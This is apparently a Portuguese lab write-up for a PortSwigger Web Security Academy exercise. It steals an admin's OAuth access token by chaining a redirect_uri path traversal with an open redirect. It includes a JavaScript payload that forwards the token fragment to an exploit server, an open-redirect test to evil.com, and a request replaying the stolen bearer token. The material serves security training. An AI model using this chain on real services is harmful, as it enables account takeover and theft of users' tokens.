# Lab 04 — Stealing OAuth Access Tokens via Open Redirect

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect
**Categoria:** OAuth

## Objetivo
Combinar uma vulnerabilidade de open redirect com bypass de `redirect_uri` para roubar o access token do administrador e obter a API key.

## Vulnerabilidade
Duas vulnerabilidades encadeadas:
1. `redirect_uri` vulnerável a path traversal — aceita URIs com `..` para escapar do caminho permitido
2. `/post/next?path=` é um open redirect — redireciona para qualquer URL passada no parâmetro `path`

O encadeamento permite redirecionar o token (fragmento de URL) para o exploit server.

## Credenciais
- Conta própria: `wiener:peter`
- Admin: conta a ser atacada

## Passos para resolver
1. Confirmar que `redirect_uri` aceita path traversal:
   ```
   redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post?postId=1
   ```
   (Se o servidor aceitar e redirecionar para `/post`, o path traversal funciona)
2. Testar o open redirect: `GET /post/next?path=https://evil.com` — confirmar que redireciona para o domínio externo
3. Criar exploit no exploit server:
   ```javascript
   <script>
   if (!document.location.hash) {
     window.location = 'https://oauth-SERVER.oauth-server.net/auth?client_id=CLIENT_ID&redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-server.net/exploit&response_type=token&nonce=RANDOM&scope=openid%20profile%20email'
   } else {
     window.location = '/?'+document.location.hash.substr(1)
   }
   </script>
   ```
4. Entregar ao admin — o access token aparece no access log como query string
5. Usar o token roubado:
   ```http
   GET /me HTTP/1.1
   Authorization: Bearer STOLEN_TOKEN
   ```
6. Submeter a API key obtida na resposta

## Payload / Exploit
```javascript
// Exploit no servidor
<script>
if (!document.location.hash) {
  window.location = 'https://oauth-SERVER.oauth-server.net/auth?client_id=CLIENT_ID&redirect_uri=https://LAB-ID.web-security-academy.net/oauth-callback/../post/next?path=https://exploit-server.net/exploit&response_type=token&nonce=RANDOM&scope=openid%20profile%20email'
} else {
  window.location = '/?'+document.location.hash.substr(1)
}
</script>
```

```http
# Uso do token roubado
GET /me HTTP/1.1
Authorization: Bearer STOLEN_TOKEN
```

## Por que funciona
No fluxo implicit, o access token é entregue no fragmento de URL (`#access_token=...`). O path traversal no `redirect_uri` permite escapar do caminho `/oauth-callback` para `/post/next`. O open redirect em `/post/next?path=` encaminha o navegador para o exploit server — com o fragmento intacto na URL. O script na segunda visita ao exploit server captura o fragmento e o envia para o access log via query string. Fragments de URL não são enviados ao servidor nos redirecionamentos HTTP normais, por isso o JavaScript é necessário para extraí-los.
